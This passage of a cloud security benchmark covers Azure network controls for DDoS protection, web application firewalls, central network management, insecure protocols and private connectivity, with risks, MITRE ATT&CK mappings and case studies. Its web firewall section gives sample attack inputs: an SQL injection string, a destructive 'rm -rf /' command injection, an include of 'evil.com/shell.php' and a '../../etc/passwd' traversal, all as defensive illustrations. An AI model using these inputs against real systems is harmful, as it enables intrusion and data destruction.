- **Amplification attacks:** Attackers exploit misconfigured servers (e.g., DNS, NTP, or Plex Media servers on UDP 32414) to amplify traffic, sending small queries that generate large responses directed at the target, overwhelming network capacity. Examples include DNS amplification or SSDP reflection attacks.

### MITRE ATT&CK

- **Impact (TA0040):** disrupts service availability through volumetric floods (e.g., UDP/ICMP) or resource overloads (e.g., HTTP floods) to deny access (e.g., T1498 - Network Denial of Service).
- **Resource Development (TA0042):** leverages compromised systems for amplification attacks (e.g., DNS/NTP reflection) to scale attack impact (e.g., T1584 - Compromise Infrastructure).

### NS-5.1: Implement DDoS protection in the appropriate network tier

Deploy DDoS protection at both network and application layers to defend against volumetric and application-specific attacks. Azure provides multiple tiers of protection: DDoS Network Protection for comprehensive VNet coverage with rapid response support, DDoS IP Protection for cost-effective protection of individual IPs, and application layer protection through WAF. Configure monitoring and alerts to validate protection effectiveness and ensure application resilience during attacks:

- **Deploy network layer DDoS protection:** Choose between DDoS Network Protection for workload deployments requiring comprehensive VNet coverage and rapid response support for attack investigation and post-attack analysis, or DDoS IP Protection for cost-effective protection of a limited number of IPs without rapid response support.
- **Deploy application layer DDoS protection:** Enable DDoS protection on Azure Web Application Firewall (WAF), Application Gateway, or Azure Front Door to defend against application layer (Layer 7) attacks.
- **Configure monitoring and alerts:** Configure alerts and monitor metrics and logs from the DDoS protection service and your applications to ensure protection effectiveness, application resilience, and desired performance during and after attacks.

Note

Even without using the above DDoS protection service, Azure offers DDoS infrastructure protection, a default platform-level protection at the network infrastructure level. This protection is provided free of charge and does not require any configuration or activation.

### Implementation example

An e-commerce organization needed comprehensive DDoS protection for customer-facing applications experiencing increasing volumetric and application-layer attack attempts during peak shopping seasons.

**Challenge:** The organization operated a global e-commerce platform with public-facing web applications, APIs, and content delivery infrastructure exposed to the internet. During peak events, the platform experienced multiple DDoS attacks including UDP floods, TCP SYN floods exhausting load balancer connection tables, HTTP floods targeting checkout APIs, and DNS amplification attacks. Without dedicated DDoS protection, these attacks caused service outages, resulting in lost revenue and customer dissatisfaction.

**Solution:**

- **DDoS Network Protection:** Enabled [Azure DDoS Network Protection](/en-us/azure/ddos-protection/ddos-protection-overview) on production virtual networks hosting customer-facing applications, providing comprehensive VNet-level protection with adaptive tuning, automatic attack detection at Layers 3 and 4, and real-time mitigation.
- **Application layer protection:** Deployed [Azure Application Gateway with WAF](/en-us/azure/web-application-firewall/ag/ag-overview) for regional applications and [Azure Front Door with WAF](/en-us/azure/web-application-firewall/afds/afds-overview) for global edge delivery, enabling Layer 7 DDoS protection with rate limiting, HTTP flood detection, and bot protection rules.
- **Protection policy configuration:** Created [DDoS protection plan](/en-us/azure/ddos-protection/manage-ddos-protection) associating all production VNets, configured adaptive tuning learning baseline traffic patterns, enabled always-on traffic monitoring, and defined protection policies covering UDP floods, TCP SYN floods, ICMP floods, and protocol attacks.
- **Monitoring and alerting:** Configured [DDoS diagnostic logs](/en-us/azure/ddos-protection/diagnostic-logging) sending attack telemetry to Log Analytics workspace, created Azure Monitor alerts triggering immediate notifications when attacks detected, established Sentinel workbook correlating DDoS attacks with application performance metrics, and configured Application Insights monitoring application health during mitigation.
- **Rapid Response engagement:** Activated [DDoS Rapid Response](/en-us/azure/ddos-protection/ddos-rapid-response) providing direct access to DDoS protection experts during active attacks for real-time attack analysis, custom mitigation strategy development, and post-attack forensics.

**Outcome:** DDoS attacks during peak shopping season were successfully mitigated with zero service disruptions. Volumetric floods, SYN floods, and HTTP floods were automatically blocked, maintaining platform availability. Rapid Response provided expert analysis for sophisticated attacks. Critical shopping periods maintained high uptime with no customer transaction latency during mitigation.

### Criticality level

Must have.

### Control mapping

- **NIST SP 800-53 Rev.5:** SC-5, SC-5(1), SC-5(2), SI-4(4)
- **PCI-DSS v4:** 6.4.2, 11.4.7
- **CIS Controls v8.1:** 13.3
- **NIST CSF v2.0:** PR.PT-05, DE.CM-01
- **ISO 27001:2022:** A.8.13, A.8.24
- **SOC 2:** CC6.1, CC7.2

## NS-6: Deploy web application firewall

*Azure Policy:* See [Azure built-in policy definitions: NS-6](mcsb-v2-controls-policy-mapping#ns-6).

### Security principle

Deploy a web application firewall (WAF) and configure rules to safeguard web applications and APIs from application-specific attacks by inspecting, detecting, and filtering malicious HTTP/HTTPS traffic.

### Risk to mitigate

Attackers exploit web application vulnerabilities to gain unauthorized access, execute malicious code, steal credentials, or exfiltrate data.

- **Injection attacks (e.g., SQL injection, command injection):** Attackers exploit input validation vulnerabilities to inject malicious code into web application queries or commands, enabling unauthorized database access, data exfiltration, or system compromise. SQL injection (SQLi) manipulates backend queries (e.g., appending ' OR '1'='1 to a login form), while command injection executes arbitrary OS commands (e.g., ; rm -rf / via a form field).
- **HTTP protocol violations and malformed requests:** Attackers send malformed HTTP requests (e.g., invalid headers, oversized payloads, or non-standard methods like TRACE) to exploit vulnerabilities in web servers or applications, potentially causing crashes or unauthorized access. These attacks target misconfigured servers or unpatched frameworks.
- **Bot-driven attacks (e.g., credential stuffing, scraping)**: Automated bots launch credential stuffing attacks (e.g., brute-forcing login endpoints with stolen credentials) or scrape sensitive content (e.g., pricing data), overloading servers or compromising user accounts. These attacks exploit weak authentication or unprotected APIs.
- **Application-specific exploits (e.g., remote file Inclusion, local file inclusion):** Attackers exploit vulnerabilities to include malicious files (e.g., include 'http://evil.com/shell.php') or access local server files (e.g., ../../etc/passwd) via manipulated URL parameters or form inputs, enabling code execution or data exposure.

### MITRE ATT&CK

- **Initial Access (TA0001):** Exploits SQL injection, XSS, or remote file inclusion to gain entry (e.g., T1190 - Exploit Public-Facing Application).
- **Execution (TA0002):** Executes malicious code via command injection, RFI, or XSS (e.g., T1059 - Command and Scripting Interpreter).
- **Credential Access (TA0006):** Steals credentials through XSS or credential stuffing (e.g., T1539 - Steal Web Session Cookie, T1110 - Brute Force).
- **Collection (TA0009):** Gathers data via SQL injection or scraping (e.g., T1213 - Data from Information Repositories).

### NS-6.1: Configure Azure WAF with appropriate rules

Enable web application firewall (WAF) capabilities in Azure Application Gateway, Azure Front Door, or Azure Content Delivery Network (CDN) to protect applications and APIs from web-based attacks. Select the appropriate service based on application requirements, configure WAF policies with built-in and custom rules, set the policy mode based on security posture, and associate the policy with the service endpoint:

- **Select the appropriate WAF service:** Choose Azure Application Gateway for VNet-hosted applications, Azure Front Door for global edge delivery, or Azure CDN for content-heavy workloads based on application requirements and architecture.
- **Configure WAF policies with built-in and custom rules:** Start with common built-in rulesets such as OWASP Core Rule Set (CRS 3.2) and bot protection (Microsoft Bot Manager) rules. Add custom rules (e.g., rate-limiting for &gt;100 requests/min) and exclusions to reduce false positives based on threat landscape and application security profile.
- **Set WAF policy mode:** Use detection mode initially or for non-critical applications to avoid disrupting legitimate traffic during setup and rule optimization. Switch to prevention mode for critical applications once rules are validated to block malicious requests.
- **Associate WAF policy with service endpoint:** Associate the WAF policy with the Application Gateway, Front Door, or CDN endpoint to ensure all HTTP/HTTPS traffic is routed through WAF for inspection.

### Implementation example

An organization needed to protect customer-facing web applications and APIs from SQL injection, XSS attacks, and bot-driven credential stuffing while maintaining performance for legitimate users.

**Challenge:** The organization had web applications deployed globally with no protection against OWASP Top 10 vulnerabilities, resulting in multiple SQL injection attempts, bot-driven attacks overwhelming login endpoints, and no visibility into malicious traffic patterns. Applications lacked rate-limiting controls, allowing API abuse and credential stuffing attacks, and there was no mechanism to distinguish legitimate users from malicious bots.

**Solution approach:**

- **WAF service selection:** Deployed [Azure Application Gateway with WAF](/en-us/azure/web-application-firewall/ag/ag-overview) for VNet-hosted applications and [Azure Front Door with WAF](/en-us/azure/web-application-firewall/afds/afds-overview) for globally distributed applications requiring edge protection and low-latency access.
- **Built-in protection rulesets:** Enabled [OWASP Core Rule Set (CRS) 3.2](/en-us/azure/web-application-firewall/ag/application-gateway-crs-rulegroups-rules) to protect against SQL injection, cross-site scripting (XSS), remote file inclusion, and other common web vulnerabilities, and activated [Microsoft Bot Manager rules](/en-us/azure/web-application-firewall/ag/bot-protection) to identify and block malicious bots while allowing legitimate search engine crawlers and monitoring services.
- **Custom rules for specific threats:** Implemented rate-limiting rules blocking clients exceeding 100 requests per minute to prevent API abuse and credential stuffing, geo-filtering rules blocking traffic from high-risk regions where services are unavailable, and IP reputation-based rules blocking requests from known malicious IP ranges identified through threat intelligence feeds.
- **Exclusion management:** Created targeted exclusions for legitimate business scenarios such as /checkout endpoints with complex form inputs that triggered false positives in OWASP rules, /upload endpoints handling large file submissions, and /api endpoints with unusual but valid header patterns from mobile applications.
- **Detection to prevention transition:** Started WAF in detection mode for two weeks to identify false positives, refined rules and exclusions based on legitimate traffic patterns, then transitioned to prevention mode for production applications to actively block threats while maintaining business continuity.

**Outcome:** The organization eliminated SQL injection and XSS exploitation attempts, substantially reduced bot-driven attacks through bot manager rules, and established comprehensive visibility into web application threats. Rate-limiting controls prevented API abuse and credential stuffing, while the phased transition from detection to prevention mode ensured legitimate users experienced no service disruption.

### Criticality level

Must have.

### Control mapping

- **NIST SP 800-53 Rev.5:** SC-7, SC-7(5), SI-10, SI-10(1), SI-11
- **PCI-DSS v4:** 6.4.1, 6.4.2, 11.4.7
- **CIS Controls v8.1:** 13.2, 13.9
- **NIST CSF v2.0:** PR.AC-05, PR.PT-05, DE.CM-04
- **ISO 27001:2022:** A.8.20, A.8.22, A.8.25
- **SOC 2:** CC6.1, CC6.6, CC7.2

## NS-7: Manage network security centrally and effectively

### Security principle

To reduce operational risk and misconfiguration in complex and fragmented network environment, use cloud native network management features to centralize, simplify, and enforce consistent network-security configurations.

### Risk to mitigate

Lack of centralized control results in overlooked or outdated security settings, increasing the risk of exploitation.

- **Inconsistent policy enforcement and misconfigurations:** Decentralized management often leads to fragmented rule sets and policy gaps, making it easier for attackers to discover and exploit weak points. Misconfigurations are more likely, increasing the chances of accidental exposure or unintended access.
- **Reduced visibility and delayed response:** Without a unified management approach, monitoring and incident response become slower and less effective. This can delay the detection of malicious activity, allowing attackers more time to escalate attacks or exfiltrate data.
- **Difficulty maintaining compliance:** Inadequate central management complicates efforts to consistently meet regulatory and industry standards, risking non-compliance and potential penalties.

### MITRE ATT&CK

- **Initial Access (TA0001):** Exploitation of misconfigurations or outdated security settings to gain unauthorized access (e.g., T1190 - Exploit Public-Facing Application, T1133 - External Remote Services).
- **Defense Evasion (TA0005):** Taking advantage of fragmented rule sets and lack of centralized monitoring to avoid detection (e.g., T1562 - Impair Defenses).
- **Lateral Movement (TA0008):** Moving laterally through the network by exploiting policy gaps or outdated segmentation (e.g., T1021 - Remote Services).
- **Command and Control (TA0011):** Using unmonitored or misconfigured network paths to establish and maintain C2 channels (e.g., T1071 - Application Layer Protocol).

### NS-7.1: Manage network security centrally and effectively

Use Azure's centralized tools and standardized practices to simplify and scale network-security management, ensuring consistent enforcement, reduced misconfiguration, and improved monitoring. Implement centralized policy enforcement, standardize firewall and routing management, enable comprehensive monitoring and analytics, and maintain resource consistency through governance practices:

- **Implement centralized policy enforcement:** Use Azure Virtual Network Manager (AVNM) to define Security Admin Rules that apply consistently across subscriptions and regions. Retain NSGs for workload-level micro-segmentation. Apply policies through network groups (e.g., by environment: prod, non-prod).
- **Standardize firewall and routing management:** Manage Azure Firewall rules through Firewall Manager with Firewall Policy objects. Standardize on IP Groups and Service Tags instead of raw IPs. Use Azure Firewall Premium where TLS inspection, IDPS, and URL filtering are required. Prefer Virtual WAN secure hubs or a shared hub-and-spoke topology to enforce routing intent consistently.
- **Enable comprehensive monitoring and analytics:** Use virtual network flow logs v2 (to replace NSG flow logs). Enable Azure Firewall diagnostic logs and integrate with Traffic Analytics, Log Analytics, and Microsoft Sentinel. Use Firewall Policy Analytics and rule hit counts to eliminate unused or duplicate rules.
- **Maintain resource consistency and governance:** Apply CAF naming conventions and mandatory resource tags to all VNets, NSGs, firewall rules, and groups. Use Defender for Cloud's Adaptive Network Hardening to refine over-permissive rules.

### Implementation example

**Use case:** Multi-region payment platform consolidates network security at scale

**Context:** A mid-size payment processor operating in East US and West Europe with 4 subscriptions (Prod, Non-Prod, Shared Services, SecOps) under one tenant needs PCI-DSS segmentation, fewer incidents from rule drift, and centralized monitoring.

**Centralized policy enforcement with Azure Virtual Network Manager:**

- **Design:** Create AVNM at the management group level. Define two Network Groups: ng-prod and ng-nonprod with dynamic membership by subscriptionId tag. Author Security Admin Rules (SARs) to enforce organizational guardrails that evaluate before NSGs: Deny-Inbound-Internet-to-Spokes (blocks unsolicited inbound from Internet to all spoke subnets), Allow-Hub-Infra (permits hub services - Firewall/Bastion - into spokes), Allow-Platform-DNS (permits DNS from hub resolvers to spokes).
- **App team boundaries:** Workloads keep NSGs for micro-segmentation (e.g., web to api :443, api to db :1433) within each spoke. NSG changes are owned by app teams; SARs are owned by the platform security team.
- **Result:** Guardrails are consistent across both regions; app teams can't accidentally create direct internet access even if an NSG is misconfigured.

**Firewall and routing management with Firewall Manager and Virtual WAN:**

- **Design:** Deploy Virtual WAN secure hubs in each region (East US, West Europe). Attach spokes to the nearest hub and enable routing intent so all Internet egress is inspected. Use Firewall Manager with a global Firewall Policy (Tier: Premium) and two child policies (Prod/Non-Prod) for environment overrides.
- **Policy structure:** Base (global) policy includes Threat Intelligence set to Alert + Deny, TLS inspection enabled for outbound HTTPS, IDPS on in balanced mode, and outbound allow rules using Service Tags (Storage, KeyVault, AzureMonitor) and IP Groups for partner endpoints. Prod child policy has stricter URL filtering (block uncategorized) and allow list for payment gateways via IP Groups. Non-Prod child policy has broader dev tooling access via Service Tags (AzureDevOps, AzureContainerRegistry).
- **Result:** Single pane to manage rules with changes propagating to both hubs. Routing is consistent, and all egress is inspected with TLS decryption where allowed.

**Monitoring and analytics with Flow Logs v2 and Sentinel:**

- **Telemetry setup:** Enable Virtual Network Flow Logs v2 on all VNets and send to a central Log Analytics workspace in the SecOps subscription. Configure Azure Firewall diagnostic logs (Application, Network, DNS, ThreatIntel, IDPS) to the same workspace. Turn on Traffic Analytics against the workspace.
- **Optimization loop:** Enable Firewall Policy Analytics and review rule hit counts monthly. Create a Sentinel workbook that correlates flow logs (north-south and east-west), firewall allow/deny hits, and IDPS signatures triggered. Automate a change request if a rule has 0 hits for 45 days (candidate for removal) or if a deny rule is hit by a production subnet (possible misroute).
- **Result:** After two review cycles, 18% of firewall rules and 22 stale NSG rules are removed, reducing rule-evaluation latency and change risk.

**Resource consistency and governance with CAF and Defender for Cloud:**

- **Standards:** Apply CAF naming (e.g., vnet-prd-eus-01, nsg-prd-eus-web-01, azfw-policy-global-01) and mandatory tags: env, owner, dataClass, costCenter.
- **Enforcement:** Use Azure Policy initiatives to require NSG on every subnet, require diagnostic settings on VNets and Firewall to central LA workspace, and deny creation without mandatory tags. Enable Defender for Cloud - Adaptive Network Hardening on all spokes with weekly action items reviewed in SecOps CAB.
- **Result:** Platform drift is surfaced quickly; over-permissive rules are tightened using Defender's data-driven recommendations.

**Rollout sequence and acceptance criteria:**

- Stand up vWAN secure hubs, attach spokes, enable routing intent (pilot spokes only). Acceptance criteria: Pilot spokes egress via firewall; no public IPs reachable directly.
- Deploy AVNM SARs to ng-nonprod, verify no breakage, then to ng-prod. Acceptance criteria: Synthetic probes confirm hub services (DNS/Bastion) still reach spokes; inbound Internet still denied.
- Enable vNet Flow Logs v2 and all firewall diagnostics; onboard Sentinel workbook. Acceptance criteria: Dashboards show flows, denies, IDPS hits per region.
- Apply Policy initiatives; remediate non-compliant items; enable Adaptive Hardening. Acceptance criteria: Compliance reaches 95%, backlog of NSG/firewall tightening items created.
- First Policy Analytics review; remove unused rules via change window. Acceptance criteria: Rule count reduced by 15% with zero customer impact.

**Operational runbook examples:**

- **Azure Virtual Network Manager SARs:** Deny Inbound Internet to Spokes (Priority 100), Allow Hub Infra to Spokes (Priority 200: src 10.0.0.0/16 hub ranges)
- **Firewall Policy structure:** azfw-policy-global-01 (Premium) with rule collections Allow-Azure-Platform-ST (Service Tags) and Allow-Partners-IPs (IP Groups: ipg-payment-gws), plus child policies azfw-policy-prd-01 and azfw-policy-npd-01
- **Diagnostics:** Destination: law-secops-01, Categories: AZFWApplicationRule, AZFWNetworkRule, AZFWIDPS, AZFWThreatIntel, AZFWDnsProxy, FlowLogV2

### Criticality level

Must have.

### Control mapping

- **NIST SP 800-53 Rev.5:** CM-2, CM-3, CM-6, CA-7, SI-4
- **PCI-DSS v4:** 1.4.5, 11.5.1, 12.4.1
- **CIS Controls v8.1:** 4.1, 4.2, 12.4, 13.6
- **NIST CSF v2.0:** PR.IP-01, DE.CM-01, DE.CM-07
- **ISO 27001:2022:** A.8.9, A.8.32, A.5.37
- **SOC 2:** CC6.6, CC7.2, CC8.1

## NS-8: Detect and disable insecure services and protocols

*Azure Policy:* See [Azure built-in policy definitions: NS-8](mcsb-v2-controls-policy-mapping#ns-8).

### Security principle

Discover and disable insecure services and protocols at the OS, application, or software package layer. Deploy compensating controls if disabling insecure services and protocols is not possible.

### Risk to mitigate

Threat actors exploit insecure and vulnerable services and protocols to compromise systems and data.

- **Cryptographic Weakness Exploitation**: SSL/TLSv1 and weak ciphers (e.g., RC4, DES) are vulnerable to MITM attacks (e.g., POODLE, BEAST), enabling adversaries to decrypt sensitive data like session tokens via padding oracle or chosen-ciphertext attacks.
- **Unauthorized Access via Protocol Exploits:** SSHv1 and SMBv1 vulnerabilities (e.g., CVE-2001-1473, CVE-2017-0144/EternalBlue) allow remote code execution or unauthenticated access, enabling initial footholds.
- **Credential Theft:** LM/NTLMv1 and wDigest store weak hashes or plaintext credentials, vulnerable to pass-the-hash or memory scraping (e.g., Mimikatz extracting LSASS data).
- **Lateral Movement:** SMBv1's unencrypted sessions and exploits (e.g., EternalBlue) enable malware propagation or credential relay across networks.

### MITRE ATT&CK

- **Initial Access (TA0001):** Exploitation of insecure protocols like SSL/TLSv1 or SSHv1, which are vulnerable to protocol downgrade attacks or known exploits, blocking unauthorized entry (e.g., T1190 - Exploit Public-Facing Application).
- **Credential Access (TA0006):** Credential theft by exploiting LM/NTLMv1 and wDigest, which store credentials in reversible formats or weak hashes, thwarting pass-the-hash or memory scraping (e.g., T1003 - OS Credential Dumping).
- **Lateral Movement (TA0008):** Inhibits attacker pivoting SMBv1 which is vulnerable to exploits like EternalBlue, preventing propagation across networks (e.g., T1021 - Remote Services).

### NS-8.1: Detect and disable insecure services and protocols

Use Microsoft Sentinel's built-in Insecure Protocol Workbook to discover and mitigate insecure services and protocols across your Azure environment. This workbook identifies usage of protocols and services that do not meet appropriate security standards, such as SSL/TLSv1, SSHv1, SMBv1, LM/NTLMv1, wDigest, weak ciphers in Kerberos, and unsigned LDAP binds. After identification, disable these insecure protocols and services. When disabling is not feasible, implement compensating controls to reduce the attack surface.

**Discover insecure protocols:** Use Microsoft Sentinel's Insecure Protocol Workbook to identify usage of SSL/TLSv1, SSHv1, SMBv1, LM/NTLMv1, wDigest, weak Kerberos ciphers, and unsigned LDAP binds across your environment.

**Disable insecure services and protocols:** Disable identified insecure services and protocols that do not meet appropriate security standards to eliminate vulnerabilities.

**Implement compensating controls:** If disabling insecure services or protocols is not possible due to business requirements or technical constraints, use compensating controls such as blocking access to resources through network security groups, Azure Firewall, or Azure Web Application Firewall to reduce the attack surface.

### Implementation example

A healthcare organization needed to eliminate insecure protocols across their Azure environment to meet HIPAA compliance requirements and reduce attack surface for protected health information.

**Challenge:** The organization operated a hybrid infrastructure with legacy applications requiring connectivity to Azure-hosted resources. Security assessment revealed widespread usage of insecure protocols including SSL/TLSv1.0 on web servers serving patient portals, SMBv1 enabled on file servers for legacy medical imaging software, LM/NTLMv1 authentication on domain controllers and application servers, wDigest authentication storing credentials in reversible format, unsigned LDAP binds on Active Directory controllers, and weak Kerberos encryption on service accounts. The organization lacked visibility into protocol usage and faced potential HIPAA compliance violations.

**Solution:**

- **Sentinel Insecure Protocol Workbook deployment:** Deployed [Microsoft Sentinel](/en-us/azure/sentinel/overview) and installed [Insecure Protocol Workbook](https://techcommunity.microsoft.com/blog/microsoftsentinelblog/azure-sentinel-insecure-protocols-workbook-implementation-guide/1197564) from content hub, connected data sources including Windows Security Event logs, Azure Monitor logs, Active Directory logs, and network flow logs, establishing comprehensive baseline of insecure protocol usage across hybrid environment.
- **Protocol discovery:** Used Insecure Protocol Workbook to identify SSL/TLSv1.0 usage on web servers, SMBv1 traffic from legacy medical imaging workstations, LM/NTLMv1 authentication patterns, wDigest enabled on Windows servers, unsigned LDAP binds from legacy applications, and weak RC4 Kerberos encryption on service accounts.
- **Systematic protocol disabling:** Created phased remediation plan validated through change advisory board, disabled TLSv1.0/1.1 on web servers after confirming patient portal users operated modern browsers supporting TLS 1.2+, disabled SMBv1 after coordinating with medical imaging vendor software upgrades, transitioned domain controllers from NTLMv1 to NTLMv2 authentication, disabled wDigest via Group Policy, enforced LDAP signing on domain controllers, and upgraded service account Kerberos encryption to AES256.
- **Compensating controls for exceptions:** Implemented network-based compensating controls for systems requiring temporary insecure protocol support including isolated VLAN for legacy medical imaging workstations requiring SMBv1, NSG rules restricting SMBv1 traffic exclusively to isolated VLAN, Azure Firewall denying outbound SMBv1 from production subnets, dedicated jump host for legacy HR applications, and enhanced monitoring through Defender for Endpoint flagging protocol usage outside approved exception subnets.
- **Continuous monitoring:** Established ongoing protocol hygiene through Microsoft Sentinel analytics rules triggering alerts for new insecure protocol connections outside approved exceptions, Azure Policy denying deployment without TLS 1.2 minimum requirement, and weekly Insecure Protocol Workbook reviews tracking remediation progress.

**Outcome:** Weak TLS connections were eliminated from patient portals. SMBv1 was disabled after medical imaging upgrades, eliminating EternalBlue vulnerability and achieving HIPAA compliance. NTLMv1 transitioned to NTLMv2, preventing pass-the-hash attacks. wDigest disabled mitigated credential theft. LDAP signing blocked unsigned queries. Kerberos upgraded to AES256, reducing Kerberoasting risk. Compensating controls contained legacy systems with zero lateral movement. Full HIPAA compliance achieved.

### Criticality level

Must have.

### Control mapping

- **NIST SP 800-53 Rev.5:** SC-8, SC-8(1), SC-13, IA-5(1)
- **PCI-DSS v4:** 2.2.4, 4.2.1, 6.2.4
- **CIS Controls v8.1:** 4.8, 9.3, 13.4
- **NIST CSF v2.0:** PR.DS-02, PR.IP-01, DE.CM-04
- **ISO 27001:2022:** A.8.24, A.8.26, A.5.14
- **SOC 2:** CC6.1, CC6.7, CC7.1

## NS-9: Connect on-premises or cloud network privately

### Security principle

Use private connections for secure communication between different networks, such as cloud service provider datacenters and on-premises infrastructure in a colocation environment.

### Risk to mitigate

When data travels over public networks, it is vulnerable to interception, unauthorized access, and tampering.

- **Data interception:** When data travels over public networks like the internet, it passes through multiple routers, switches, and service providers, any of which could be compromised or monitored by malicious actors. Attackers can deploy packet sniffing tools (e.g., Wireshark) to capture data packets. If the data is unencrypted or weakly encrypted, sensitive information - such as login credentials, financial details, or proprietary business data - can be exposed.
- **Man-in-the-Middle (MitM) Attacks:** In a MitM attack, an attacker secretly intercepts and potentially alters the communication between two parties who believe they are directly communicating with each other. This poses a severe threat to sensitive operations like financial transactions or authentication processes.
- **Unauthorized access:** Public or inadequately secured networks increase the likelihood of unauthorized users gaining access or tampering to private systems or resources. Attackers can exploit network weaknesses to reach internal infrastructure that should remain inaccessible from the outside.

### MITRE ATT&CK

- **Initial Access (TA0001):** Exploitation of unencrypted or weakly encrypted protocols (e.g., HTTP or outdated TLS versions) vulnerable to packet sniffing or MitM attacks, enabling unauthorized entry into systems (e.g., T1190 - Exploit Public-Facing Application).
- **Credential Access (TA0006):** Theft of credentials via intercepted network traffic, exploiting cleartext protocols (e.g., Telnet or FTP) or weak encryption susceptible to decryption, facilitating unauthorized access (e.g., T1040 - Network Sniffing).
- **Lateral Movement (TA0008):** Propagation within networks by exploiting misconfigured or exposed services (e.g., unpatched RDP or SMB), allowing attackers to pivot using stolen credentials or vulnerabilities (e.g., T1021 - Remote Services).

### NS-9.1: Use Azure virtual private network (VPN) for lightweight site-to-site or point-to-site connectivity

Use Azure virtual private network (VPN) to create secure, encrypted connections between on-premises sites or end-user devices and Azure virtual networks for lightweight connectivity scenarios. Azure VPN provides a cost-effective solution for site-to-site connectivity (connecting entire networks) or point-to-site connectivity (connecting individual devices) without requiring dedicated infrastructure:

- **Deploy site-to-site VPN:** Use site-to-site VPN to securely connect your on-premises network to Azure virtual network, enabling seamless communication between on-premises resources and Azure workloads.
- **Deploy point-to-site VPN:** Use point-to-site VPN to enable individual end-user devices (laptops, workstations) to securely connect to Azure virtual network from remote locations.

### NS-9.2: Use Azure ExpressRoute (or Virtual WAN) for enterprise-level high performance connections

Use Azure ExpressRoute or Azure Virtual WAN to establish private, high-performance, low-latency connections between Azure datacenters and on-premises infrastructure in colocation environments. These enterprise-grade solutions bypass the public internet, providing dedicated bandwidth, predictable performance, and enhanced security for mission-critical workloads requiring consistent connectivity:

- **Deploy ExpressRoute for dedicated private connectivity:** Use Azure ExpressRoute to create a private connection between your on-premises infrastructure and Azure datacenters through a connectivity provider, ensuring dedicated bandwidth and predictable latency for enterprise workloads.
- **Deploy Virtual WAN for global connectivity:** Use Azure Virtual WAN to build a global network connecting multiple sites, branches, and Azure regions through a unified hub-and-spoke architecture with integrated security and routing capabilities.

### NS-9.3: Use VNet or subnet peering to join virtual networks

Use virtual network peering or subnet peering to establish private connectivity between Azure virtual networks without routing traffic over the public internet. Network traffic between peered virtual networks remains on the Azure backbone network, providing low-latency, high-bandwidth connections with no encryption overhead. Choose subnet peering when full virtual network connectivity is unnecessary, limiting exposure to only specific subnets:

- **Deploy virtual network peering:** Use virtual network peering to connect entire Azure virtual networks, enabling resources in different VNets to communicate privately as if they were in the same network.

### Implementation example

A multinational financial services organization needed secure, high-performance connectivity between on-premises data centers, branch offices, and Azure cloud resources while eliminating public internet exposure for sensitive financial transactions.

**Challenge:** The organization operated multiple on-premises data centers with branch offices globally, requiring connectivity to Azure-hosted applications processing financial transactions and customer data. Initial architecture used site-to-site VPN over the internet, experiencing unpredictable latency, bandwidth limitations during peak trading hours, security concerns about financial data traversing public internet despite encryption, and compliance requirements mandating private connectivity for PCI-DSS and GDPR. Remote employees connecting via point-to-site VPN experienced inconsistent performance and authentication issues. Applications in different Azure regions required low-latency inter-region communication without routing through on-premises hubs.

**Solution:**

- **ExpressRoute for primary data center connectivity:** Deployed [Azure ExpressRoute](/en-us/azure/expressroute/expressroute-introduction) circuits at primary data centers through co-location facilities with ExpressRoute connectivity providers, establishing private Layer 3 connectivity to Azure backbone network with consistent low latency, configured ExpressRoute with Microsoft peering for Azure PaaS services and private peering for VNet-hosted resources, implemented BGP routing with active-active configuration for high availability and automatic failover.
- **Site-to-site VPN for branch office connectivity:** Deployed [site-to-site VPN](/en-us/azure/vpn-gateway/tutorial-site-to-site-portal) for branch offices lacking co-location facility access, creating VPN Gateway in hub VNet with active-active configuration for high availability, configured IPsec/IKE tunnels with strong cryptography meeting financial sector security standards, implemented BGP routing for dynamic path selection allowing branches to connect to nearest regional hub, established redundant tunnels ensuring connectivity during maintenance windows.
- **Point-to-site VPN for remote employees:** Configured [point-to-site VPN](https://techcommunity.microsoft.com/blog/itopstalkblog/step-by-step-creating-an-azure-point-to-site-vpn/326264) with Microsoft Entra ID authentication for remote employees requiring secure access to Azure-hosted applications, enabled certificate-based authentication as fallback for scenarios without internet access to Microsoft Entra ID, assigned client IP addresses from dedicated pool routed to Azure VNet resources via user-defined routes, implemented OpenVPN protocol for macOS/Linux clients and IKEv2/SSTP for Windows clients providing broad device compatibility, configured split tunneling allowing direct internet access for non-corporate traffic while routing Azure-bound traffic through VPN tunnel optimizing bandwidth.
- **Virtual WAN for global mesh connectivity:** Deployed [Azure Virtual WAN](https://techcommunity.microsoft.com/blog/fasttrackforazureblog/azure-virtual-wan-configuration-best-practices/4192825) with secure hubs in multiple regions providing global transit architecture, connected ExpressRoute circuits to Virtual WAN hubs enabling any-to-any connectivity between data centers and Azure regions without routing through on-premises hubs, integrated site-to-site VPN connections from branch offices to nearest Virtual WAN hub with automatic routing optimization, enabled Azure Firewall in each Virtual WAN hub providing centralized security inspection for traffic between branches, data centers, and Azure VNets, configured routing policies implementing global transit routing allowing branch offices to communicate with on-premises data centers via Azure backbone.
- **VNet peering for Azure inter-region connectivity:** Implemented [virtual network peering](/en-us/azure/virtual-network/tutorial-connect-virtual-networks?tabs=portal) connecting spoke VNets to Virtual WAN hub VNets in each region, enabled [global VNet peering](https://techcommunity.microsoft.com/blog/azurenetworkingblog/subnet-peering/4397640) for cross-region application connectivity providing low latency over Azure backbone, configured gateway transit allowing spoke VNets to use Virtual WAN hub VPN/ExpressRoute gateways without deploying additional gateways reducing cost and complexity, implemented network security groups on spoke subnets controlling traffic flow between peered VNets with least-privilege access.
- **Traffic optimization and monitoring:** Configured ExpressRoute circuits with QoS markings prioritizing financial transaction traffic over bulk data transfers, enabled [Connection Monitor](/en-us/azure/network-watcher/connection-monitor-overview) tracking latency, packet loss, and availability for ExpressRoute circuits and VPN connections with alerting for degradation, implemented Azure Monitor workbooks visualizing global connectivity topology showing active connections, bandwidth utilization, and failover events, established baselines for acceptable performance with automated alerts for threshold breaches.

**Outcome:** Private connectivity was achieved for all financial transactions, meeting PCI-DSS requirements. ExpressRoute provided consistent low latency for real-time trading. Virtual WAN substantially reduced branch-to-data center latency. Remote employees successfully connected via point-to-site VPN with improved authentication. Global VNet peering enabled efficient cross-region disaster recovery. Cost optimization achieved through Virtual WAN consolidation.

### Criticality level

Must have.

### Control mapping

- **NIST SP 800-53 Rev.5:** SC-7, SC-7(4), SC-8
- **PCI-DSS v4:** 1.2.1, 2.2.7, 4.2.1
- **CIS Controls v8.1:** 12.8, 13.8
- **NIST CSF v2.0:** PR.AC-05, PR.DS-02
- **ISO 27001:2022:** A.8.21, A.8.22, A.5.14
- **SOC 2:** CC6.6, CC6.7

